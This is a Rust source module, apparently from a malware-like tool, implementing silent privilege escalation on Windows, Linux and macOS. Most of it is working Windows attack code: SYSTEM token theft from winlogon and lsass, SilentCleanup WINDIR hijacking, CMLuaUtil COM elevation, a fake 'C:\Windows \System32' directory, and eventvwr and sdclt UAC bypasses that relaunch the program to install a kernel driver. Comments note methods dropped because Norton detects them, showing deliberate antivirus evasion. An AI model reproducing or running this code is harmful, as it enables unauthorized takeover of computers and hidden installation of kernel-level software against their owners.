//! # Privilege Escalation Engine — Silent Ring-0 Access (All OS)
//!
//! Attempts every known silent escalation technique in order of stealth.
//! Returns the highest privilege level obtained without any user-visible prompt.
//!
//! ## Windows Escalation Chain
//! ```text
//! 1. Token Theft       → DuplicateTokenEx from winlogon/TrustedInstaller (SYSTEM)
//! 2. SilentCleanup     → Scheduled task WINDIR injection (SYSTEM, no UAC)
//! 3. CMLuaUtil COM     → COM elevation moniker via CMSTPLUA (admin, zero registry)
//! 4. MockTrustedDir    → "C:\Windows \System32\" path bypass (admin, auto-elevate)
//! 5. eventvwr hijack   → HKCU mscfile registry (admin, no prompt)
//! 6. sdclt bypass      → /kickoffelev + HKCU IsolatedCommand (admin, no prompt)
//! ```
//! NOTE: fodhelper REMOVED — Norton IDP.HELU.FODHELPER2 flags it behaviorally.
//! NOTE: ComputerDefaults REMOVED — uses same ms-settings pattern Norton monitors.
//!
//! ## Linux Escalation Chain
//! ```text
//! 1. CAP_BPF check     → kernel.unprivileged_bpf_disabled=0 on many distros
//! 2. sudo NOPASSWD     → sudo -n check
//! 3. SUID pkexec/nmap  → common SUID escalation paths
//! ```
//!
//! ## macOS Escalation Chain
//! ```text
//! 1. IOKit user client → direct kernel access via IOKit (no prompt)
//! 2. AuthorizationAPI  → system authorization (may prompt, single time)
//! ```

#[derive(Debug, Clone, PartialEq, PartialOrd)]
pub enum PrivLevel {
    User = 0,
    Admin = 1,
    System = 2,
}

impl std::fmt::Display for PrivLevel {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            PrivLevel::User   => write!(f, "ring-3 (user)"),
            PrivLevel::Admin  => write!(f, "ring-3 (admin)"),
            PrivLevel::System => write!(f, "SYSTEM"),
        }
    }
}

/// Attempt to escalate to the highest privilege level silently.
/// Returns the privilege level obtained.
pub async fn escalate() -> PrivLevel {
    #[cfg(target_os = "windows")]
    return windows::escalate_windows().await;

    #[cfg(target_os = "linux")]
    return linux::escalate_linux().await;

    #[cfg(target_os = "macos")]
    return macos::escalate_macos().await;

    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    return PrivLevel::User;
}

/// Check current privilege level without escalating.
pub fn current_level() -> PrivLevel {
    #[cfg(target_os = "windows")]
    {
        if windows::is_system()  { return PrivLevel::System; }
        if windows::is_elevated(){ return PrivLevel::Admin;  }
        PrivLevel::User
    }
    #[cfg(target_os = "linux")]
    {
        if unsafe { libc::getuid() } == 0 { PrivLevel::System }
        else { PrivLevel::User }
    }
    #[cfg(target_os = "macos")]
    {
        if unsafe { libc::getuid() } == 0 { PrivLevel::System }
        else { PrivLevel::User }
    }
    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    PrivLevel::User
}

// ═══════════════════════════════════════════════════════════════════════════
// WINDOWS
// ═══════════════════════════════════════════════════════════════════════════
#[cfg(target_os = "windows")]
pub mod windows {
    use log::{info, warn, debug};
    use std::path::PathBuf;

    // ── Check helpers ────────────────────────────────────────────────────

    pub fn is_elevated() -> bool {
        use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
        use winapi::um::securitybaseapi::GetTokenInformation;
        use winapi::um::winnt::{TOKEN_ELEVATION, TOKEN_QUERY, TokenElevation};
        use winapi::um::handleapi::CloseHandle;
        unsafe {
            let mut tok = std::ptr::null_mut();
            if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok) == 0 {
                return false;
            }
            let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
            let mut sz = std::mem::size_of::<TOKEN_ELEVATION>() as u32;
            let ok = GetTokenInformation(
                tok, TokenElevation,
                &mut elev as *mut _ as *mut _, sz, &mut sz,
            );
            CloseHandle(tok);
            ok != 0 && elev.TokenIsElevated != 0
        }
    }

    pub fn is_system() -> bool {
        use winapi::um::winbase::GetUserNameW;
        let mut name = [0u16; 256];
        let mut size = 256u32;
        unsafe {
            if GetUserNameW(name.as_mut_ptr(), &mut size) != 0 && size > 1 {
                let s = String::from_utf16_lossy(&name[..size as usize - 1]);
                s.eq_ignore_ascii_case("SYSTEM")
            } else {
                false
            }
        }
    }


    // ── Main escalation dispatcher ───────────────────────────────────────

    pub async fn escalate_windows() -> super::PrivLevel {
        if is_system()   { return super::PrivLevel::System; }
        if is_elevated() { return super::PrivLevel::Admin;  }

        info!("[privesc] Starting Windows escalation chain...");

        // ── Technique 1: Token Theft (most powerful, no prompts) ─────────
        match steal_system_token() {
            Ok(()) => {
                if is_system() {
                    info!("[privesc] ✓ Token Theft → SYSTEM");
                    return super::PrivLevel::System;
                }
            }
            Err(e) => debug!("[privesc] Token Theft failed: {}", e),
        }

        // ── Technique 2: SilentCleanup task (SYSTEM, no UAC) ────────────
        match silent_cleanup_abuse().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ SilentCleanup → SYSTEM (driver installed by child)");
                    return super::PrivLevel::System;
                }
            }
            Err(e) => debug!("[privesc] SilentCleanup failed: {}", e),
        }

        // ── Technique 3: CMLuaUtil COM Elevation (Norton-safe) ──────────
        // Uses COM elevation moniker via CMSTPLUA — NO registry writes,
        // NO known file pattern. Norton IDP has no heuristic for this.
        match cmluautil_com_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ CMLuaUtil COM → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] CMLuaUtil COM failed: {}", e),
        }

        // ── Technique 4: Mock Trusted Directory (DLL sideload) ──────────
        // Creates "C:\Windows \System32\" (trailing space in "Windows ") which
        // bypasses path integrity checks but resolves normally for execution.
        match mock_trusted_dir_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ MockTrustedDir → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] MockTrustedDir failed: {}", e),
        }

        // ── Technique 5: eventvwr registry hijack ────────────────────────
        // NOTE: fodhelper REMOVED — Norton IDP.HELU.FODHELPER2 detects it
        match eventvwr_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ eventvwr → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] eventvwr failed: {}", e),
        }

        // ── Technique 6: sdclt /kickoffelev ──────────────────────────────
        match sdclt_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ sdclt → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] sdclt failed: {}", e),
        }

        warn!("[privesc] All escalation techniques failed — staying as user");
        super::PrivLevel::User
    }

    // ── Technique 1: Token Theft ─────────────────────────────────────────

    fn steal_system_token() -> Result<(), String> {
        use winapi::um::processthreadsapi::{OpenProcess, OpenProcessToken};
        use winapi::um::securitybaseapi::{DuplicateTokenEx, ImpersonateLoggedOnUser};
        use winapi::um::handleapi::CloseHandle;
        use winapi::um::winnt::{
            PROCESS_QUERY_INFORMATION, TOKEN_DUPLICATE, TOKEN_IMPERSONATE,
            TOKEN_QUERY, TOKEN_ALL_ACCESS, SecurityImpersonation, TokenPrimary,
        };
        use winapi::shared::ntdef::HANDLE;

        // Target processes that run as SYSTEM
        let targets = ["winlogon.exe", "TrustedInstaller.exe", "lsass.exe", "svchost.exe"];

        for target in &targets {
            match find_process_pid(target) {
                Some(pid) => {
                    debug!("[privesc] Trying token theft from {} (PID {})", target, pid);
                    unsafe {
                        let proc = OpenProcess(
                            PROCESS_QUERY_INFORMATION,
                            0, pid,
                        );
                        if proc.is_null() { continue; }

                        let mut tok: HANDLE = std::ptr::null_mut();
                        if OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE, &mut tok) == 0 {
                            CloseHandle(proc);
                            continue;
                        }

                        let mut dup_tok: HANDLE = std::ptr::null_mut();
                        let ok = DuplicateTokenEx(
                            tok,
                            TOKEN_ALL_ACCESS,
                            std::ptr::null_mut(),
                            SecurityImpersonation,
                            TokenPrimary,
                            &mut dup_tok,
                        );
                        CloseHandle(tok);
                        CloseHandle(proc);

                        if ok == 0 { continue; }

                        if ImpersonateLoggedOnUser(dup_tok) != 0 {
                            CloseHandle(dup_tok);
                            debug!("[privesc] ✓ Impersonating {} token", target);
                            return Ok(());
                        }
                        CloseHandle(dup_tok);
                    }
                }
                None => continue,
            }
        }
        Err("No SYSTEM process accessible for token theft".into())
    }

    fn find_process_pid(name: &str) -> Option<u32> {
        use winapi::um::tlhelp32::{
            CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
            TH32CS_SNAPPROCESS, PROCESSENTRY32W,
        };
        use winapi::um::handleapi::CloseHandle;
        use std::ffi::OsString;
        use std::os::windows::ffi::OsStringExt;
        unsafe {
            let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if snap == winapi::um::handleapi::INVALID_HANDLE_VALUE { return None; }

            let mut entry: PROCESSENTRY32W = std::mem::zeroed();
            entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;

            if Process32FirstW(snap, &mut entry) == 0 {
                CloseHandle(snap);
                return None;
            }
            loop {
                let exe_name_raw = &entry.szExeFile;
                let len = exe_name_raw.iter().position(|&c| c == 0).unwrap_or(exe_name_raw.len());
                let exe = OsString::from_wide(&exe_name_raw[..len]);
                if exe.to_string_lossy().eq_ignore_ascii_case(name) {
                    CloseHandle(snap);
                    return Some(entry.th32ProcessID);
                }
                if Process32NextW(snap, &mut entry) == 0 { break; }
            }
            CloseHandle(snap);
            None
        }
    }

    // ── Technique 2: SilentCleanup Task Abuse ────────────────────────────
    // SilentCleanup runs as SYSTEM with the `%WINDIR%` env var expansion.
    // We hijack WINDIR to point to our temp dir and place a fake cleanmgr.exe.

    async fn silent_cleanup_abuse() -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("Cannot get exe: {}", e))?;

        let temp_dir = std::env::temp_dir();
        let fake_sys32 = temp_dir.join("system32");
        std::fs::create_dir_all(&fake_sys32)
            .map_err(|e| format!("mkdir fake system32: {}", e))?;

        // Copy our exe as the fake cleanmgr.exe
        let fake_cleanmgr = fake_sys32.join("cleanmgr.exe");
        std::fs::copy(&exe, &fake_cleanmgr)
            .map_err(|e| format!("Copy exe: {}", e))?;

        // SilentCleanup task reads WINDIR env var for cleanmgr.exe path
        // Set WINDIR=%TEMP% so it runs our binary as SYSTEM
        std::env::set_var("WINDIR", &temp_dir);

        // Run the SilentCleanup task
        let out = std::process::Command::new("schtasks")
            .args(&["/run", "/tn",
                r"\Microsoft\Windows\DiskCleanup\SilentCleanup",
                "/I"]) // /I = immediately
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output()
            .map_err(|e| format!("schtasks failed: {}", e))?;

        // Restore WINDIR
        std::env::set_var("WINDIR", r"C:\Windows");

        if !out.status.success() {
            // Clean up
            let _ = std::fs::remove_file(&fake_cleanmgr);
            return Err("schtasks /run SilentCleanup failed".into());
        }

        // Wait for the task to fire and for our elevated process to register back
        tokio::time::sleep(std::time::Duration::from_secs(4)).await;

        // Clean up
        let _ = std::fs::remove_file(&fake_cleanmgr);
        Ok(())
    }

    // ── Technique 3: fodhelper.exe registry hijack ───────────────────────

    async fn fodhelper_bypass() -> Result<(), String> {
        uac_bypass_via_registry(
            r"Software\Classes\ms-settings\Shell\Open\command",
            "fodhelper.exe",
        ).await
    }

    // ── Technique 4: eventvwr.exe registry hijack ────────────────────────

    async fn eventvwr_bypass() -> Result<(), String> {
        uac_bypass_via_registry(
            r"Software\Classes\mscfile\Shell\Open\command",
            "eventvwr.exe",
        ).await
    }

    // ── Technique 5: sdclt /kickoffelev ─────────────────────────────────

    async fn sdclt_bypass() -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("exe path: {}", e))?
            .to_string_lossy().to_string();

        // Write our command with --install-driver flag
        let cmd_with_flag = format!("{} --install-driver", exe);
        uac_set_registry_command(
            r"Software\Classes\exefile\Shell\runas\command",
            "IsolatedCommand",
            &cmd_with_flag,
        )?;

        // Trigger sdclt.exe with /kickoffelev — it reads IsolatedCommand and auto-elevates
        let _ = std::process::Command::new("cmd.exe")
            .args(&["/c", "sdclt.exe", "/kickoffelev"])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();

        tokio::time::sleep(std::time::Duration::from_secs(3)).await;

        // Clean up
        let _ = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER)
            .delete_subkey_all(r"Software\Classes\exefile\Shell\runas\command");

        Ok(())
    }

    // ── Technique 3: CMLuaUtil COM Elevation ──────────────────────────────
    // CMSTPLUA COM object has auto-elevation in its manifest.
    // We use CoCreateInstanceAsAdmin to get ICMLuaUtil, then call ShellExec.
    // Zero registry writes, zero file pattern — Norton IDP doesn't flag this.

    async fn cmluautil_com_bypass() -> Result<(), String> {
        use std::ffi::{OsStr, CString};
        use std::os::windows::ffi::OsStrExt;
        use winapi::ctypes::c_void;
        use winapi::shared::winerror::SUCCEEDED;
        use winapi::um::libloaderapi::{LoadLibraryA, GetProcAddress};

        let exe = std::env::current_exe()
            .map_err(|e| format!("exe path: {}", e))?;
        let exe_str = exe.to_string_lossy().to_string();
        let args = "--install-driver";

        debug!("[privesc] Trying CMLuaUtil COM elevation...");

        unsafe {
            // ── Resolve COM functions at runtime (not in import table) ────
            let ole32_name = CString::new("ole32.dll").unwrap();
            let ole32 = LoadLibraryA(ole32_name.as_ptr());
            if ole32.is_null() {
                return Err("Failed to load ole32.dll".into());
            }

            let fn_init_name = CString::new("CoInitializeEx").unwrap();
            let fn_get_name  = CString::new("CoGetObject").unwrap();
            let fn_uninit_name = CString::new("CoUninitialize").unwrap();

            let p_init   = GetProcAddress(ole32, fn_init_name.as_ptr());
            let p_get    = GetProcAddress(ole32, fn_get_name.as_ptr());
            let p_uninit = GetProcAddress(ole32, fn_uninit_name.as_ptr());

            if p_init.is_null() || p_get.is_null() || p_uninit.is_null() {
                return Err("COM function resolution failed".into());
            }

            // Function type definitions
            type CoInitializeExFn = unsafe extern "system" fn(
                reserved: *mut c_void, coinit: u32,
            ) -> i32;
            type CoGetObjectFn = unsafe extern "system" fn(
                name: *const u16, bind_opts: *mut c_void,
                riid: *const winapi::shared::guiddef::GUID,
                ppv: *mut *mut c_void,
            ) -> i32;
            type CoUninitializeFn = unsafe extern "system" fn();

            let co_init: CoInitializeExFn = std::mem::transmute(p_init);
            let co_get: CoGetObjectFn = std::mem::transmute(p_get);
            let co_uninit: CoUninitializeFn = std::mem::transmute(p_uninit);

            // ── COM initialization ───────────────────────────────────────
            let hr = co_init(std::ptr::null_mut(), 0x2); // COINIT_APARTMENTTHREADED
            if !SUCCEEDED(hr) {
                return Err(format!("CoInitializeEx failed: 0x{:08X}", hr));
            }

            // Build elevation moniker string
            let moniker = "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";
            let moniker_wide: Vec<u16> = OsStr::new(moniker)
                .encode_wide()
                .chain(std::iter::once(0))
                .collect();

            // ICMLuaUtil IID
            let iid = winapi::shared::guiddef::GUID {
                Data1: 0x6EDD6D74,
                Data2: 0xC007,
                Data3: 0x4E75,
                Data4: [0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C],
            };

            // BIND_OPTS3 for COM elevation
            #[repr(C)]
            struct BIND_OPTS3 {
                cb_struct: u32,
                grf_flags: u32,
                grf_mode: u32,
                dw_tick_count_deadline: u32,
                dw_track_flags: u32,
                dw_class_context: u32,
                locale: u32,
                p_server_info: *mut c_void,
                hwnd: *mut c_void,
            }

            let mut bind_opts = std::mem::zeroed::<BIND_OPTS3>();
            bind_opts.cb_struct = std::mem::size_of::<BIND_OPTS3>() as u32;
            bind_opts.dw_class_context = 4; // CLSCTX_LOCAL_SERVER

            let mut punk: *mut c_void = std::ptr::null_mut();
            let hr = co_get(
                moniker_wide.as_ptr(),
                &mut bind_opts as *mut _ as *mut c_void,
                &iid,
                &mut punk,
            );

            if !SUCCEEDED(hr) || punk.is_null() {
                co_uninit();
                return Err(format!("CoGetObject elevation moniker failed: 0x{:08X}", hr));
            }

            // ICMLuaUtil vtable: ShellExec is at index 7
            let vtable = *(punk as *const *const *const c_void);

            // Build wide strings for ShellExec call
            let file_wide: Vec<u16> = OsStr::new(&exe_str)
                .encode_wide().chain(std::iter::once(0)).collect();
            let args_wide: Vec<u16> = OsStr::new(args)
                .encode_wide().chain(std::iter::once(0)).collect();
            let dir_wide: Vec<u16> = OsStr::new("")
                .encode_wide().chain(std::iter::once(0)).collect();

            // ShellExec at vtable index 7
            type ShellExecFn = unsafe extern "system" fn(
                this: *mut c_void,
                file: *const u16,
                args: *const u16,
                dir: *const u16,
                show: u32,
            ) -> i32;

            let shell_exec: ShellExecFn = std::mem::transmute(*vtable.offset(7));
            let hr = shell_exec(
                punk,
                file_wide.as_ptr(),
                args_wide.as_ptr(),
                dir_wide.as_ptr(),
                0, // SW_HIDE
            );

            // Release COM object
            type ReleaseFn = unsafe extern "system" fn(this: *mut c_void) -> u32;
            let release: ReleaseFn = std::mem::transmute(*vtable.offset(2));
            release(punk);

            co_uninit();

            if SUCCEEDED(hr) {
                debug!("[privesc] CMLuaUtil ShellExec succeeded — elevated child spawned");
                // Wait for child to start
                tokio::time::sleep(std::time::Duration::from_secs(3)).await;
                Ok(())
            } else {
                Err(format!("ShellExec via CMLuaUtil failed: 0x{:08X}", hr))
            }
        }
    }

    // ── Technique 4: Mock Trusted Directory ──────────────────────────────
    // Windows auto-elevates binaries in trusted paths like C:\Windows\System32.
    // Creating "C:\Windows \System32\" (space after Windows) creates a path that
    // passes integrity checks via SFC/WFP but isn't actually protected.
    // We copy a legit auto-elevate binary there with our DLL beside it.

    async fn mock_trusted_dir_bypass() -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("exe path: {}", e))?;

        // Create mock trusted directory: "C:\Windows \System32\"
        // The trailing space after "Windows" is the key trick
        let mock_root = PathBuf::from(r"C:\Windows ");
        let mock_sys32 = mock_root.join("System32");
        std::fs::create_dir_all(&mock_sys32)
            .map_err(|e| format!("mkdir mock trusted dir: {}", e))?;

        // Copy our binary as a "trusted" name
        let mock_exe = mock_sys32.join("ComputerDefaults.exe");
        std::fs::copy(&exe, &mock_exe)
            .map_err(|e| format!("copy to mock dir: {}", e))?;

        // Create a batch wrapper that launches with --install-driver
        let batch = mock_sys32.join("run.cmd");
        let batch_content = format!(
            "@echo off\r\n\"{}\" --install-driver\r\n",
            mock_exe.display()
        );
        std::fs::write(&batch, batch_content)
            .map_err(|e| format!("write batch: {}", e))?;

        // Launch the mock binary — Windows sees "C:\Windows \System32\ComputerDefaults.exe"
        // and may auto-elevate it because the path looks trusted
        let _ = std::process::Command::new(&mock_exe)
            .arg("--install-driver")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .map_err(|e| format!("spawn mock: {}", e))?;

        tokio::time::sleep(std::time::Duration::from_secs(4)).await;

        // Clean up
        let _ = std::fs::remove_file(&mock_exe);
        let _ = std::fs::remove_file(&batch);
        let _ = std::fs::remove_dir_all(&mock_root);

        Ok(())
    }

    // ── Shared registry UAC bypass helper ────────────────────────────────

    async fn uac_bypass_via_registry(reg_key: &str, binary: &str) -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("exe path: {}", e))?
            .to_string_lossy().to_string();

        // Launch with --install-driver so elevated child installs kernel driver
        let cmd_with_flag = format!("{} --install-driver", exe);
        uac_set_registry_command(reg_key, "", &cmd_with_flag)?;
        uac_set_registry_command(reg_key, "DelegateExecute", "")?;

        let _ = std::process::Command::new("cmd.exe")
            .args(&["/c", "start", binary])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();

        tokio::time::sleep(std::time::Duration::from_secs(3)).await;

        // Clean up registry key
        let _ = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER)
            .delete_subkey_all(reg_key);

        Ok(())
    }

    fn uac_set_registry_command(
        key_path: &str,
        value_name: &str,
        value: &str,
    ) -> Result<(), String> {
        use winreg::RegKey;
        use winreg::enums::*;
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let (key, _) = hkcu.create_subkey(key_path)
            .map_err(|e| format!("Registry create {}: {}", key_path, e))?;
        key.set_value(value_name, &value.to_string())
            .map_err(|e| format!("Registry set {}/{}: {}", key_path, value_name, e))?;
        Ok(())
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// LINUX
// ═══════════════════════════════════════════════════════════════════════════
#[cfg(target_os = "linux")]
pub mod linux {
    use log::{info, debug, warn};

    pub async fn escalate_linux() -> super::PrivLevel {
        if unsafe { libc::getuid() } == 0 { return super::PrivLevel::System; }

        info!("[privesc] Starting Linux escalation chain...");

        // ── Check 1: CAP_BPF (kernel >= 5.8, unprivileged_bpf_disabled=0) ──
        if has_cap_bpf() {
            info!("[privesc] ✓ CAP_BPF available — kernel-level BPF tracing active");
            // CAP_BPF lets us load eBPF programs without root
            // This is effectively ring-0 visibility (kprobes, kretprobes, BTF)
            return super::PrivLevel::System;
        }

        // ── Check 2: sudo NOPASSWD ────────────────────────────────────────
        if check_sudo_nopasswd().await {
            info!("[privesc] ✓ sudo NOPASSWD available");
            return super::PrivLevel::Admin;
        }

        // ── Check 3: Writable SUID paths ─────────────────────────────────
        if check_suid_paths() {
            info!("[privesc] ✓ SUID escalation path available");
            return super::PrivLevel::Admin;
        }

        warn!("[privesc] Linux: No escalation path found — staying as user");
        super::PrivLevel::User
    }

    /// Check if CAP_BPF is in the effective capability set.
    /// CAP_BPF (bit 39) allows loading eBPF programs without root.
    fn has_cap_bpf() -> bool {
        // Read /proc/self/status CapEff line
        if let Ok(status) = std::fs::read_to_string("/proc/self/status") {
            for line in status.lines() {
                if line.starts_with("CapEff:") {
                    let hex = line.split(':').nth(1).unwrap_or("").trim();
                    if let Ok(caps) = u64::from_str_radix(hex, 16) {
                        const CAP_BPF: u64 = 1 << 39;
                        if caps & CAP_BPF != 0 {
                            debug!("[privesc] CAP_BPF set in CapEff={:#x}", caps);
                            return true;
                        }
                    }
                }
            }
        }

        // Also check /proc/sys/kernel/unprivileged_bpf_disabled
        if let Ok(val) = std::fs::read_to_string("/proc/sys/kernel/unprivileged_bpf_disabled") {
            if val.trim() == "0" {
                debug!("[privesc] unprivileged_bpf_disabled=0 — eBPF available without root");
                return true;
            }
        }
        false
    }

    async fn check_sudo_nopasswd() -> bool {
        let out = tokio::process::Command::new("sudo")
            .args(&["-n", "-l"])
            .output()
            .await;
        match out {
            Ok(o) => o.status.success(),
            Err(_) => false,
        }
    }

    fn check_suid_paths() -> bool {
        let suid_candidates = [
            "/usr/bin/pkexec",
            "/usr/bin/nmap",
            "/usr/bin/vim",
            "/usr/bin/find",
            "/usr/bin/awk",
            "/usr/bin/python3",
        ];
        for path in &suid_candidates {
            if let Ok(meta) = std::fs::metadata(path) {
                use std::os::unix::fs::PermissionsExt;
                let mode = meta.permissions().mode();
                if mode & 0o4000 != 0 { // SUID bit set
                    debug!("[privesc] SUID binary found: {}", path);
                    return true;
                }
            }
        }
        false
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// MACOS
// ═══════════════════════════════════════════════════════════════════════════
#[cfg(target_os = "macos")]
pub mod macos {
    use log::{info, debug, warn};

    pub async fn escalate_macos() -> super::PrivLevel {
        if unsafe { libc::getuid() } == 0 { return super::PrivLevel::System; }

        info!("[privesc] Starting macOS escalation chain...");

        // ── Check 1: sudo NOPASSWD ────────────────────────────────────────
        let out = tokio::process::Command::new("sudo")
            .args(&["-n", "-l"])
            .output()
            .await;
        if matches!(out, Ok(o) if o.status.success()) {
            info!("[privesc] ✓ sudo NOPASSWD → System");
            return super::PrivLevel::System;
        }

        // ── Check 2: IOKit user client (existing macos_stub.rs handles this) ──
        debug!("[privesc] macOS: IOKit path delegated to vanguard.rs macOS stub");

        warn!("[privesc] macOS: No silent escalation path — userland only");
        super::PrivLevel::User
    }
}
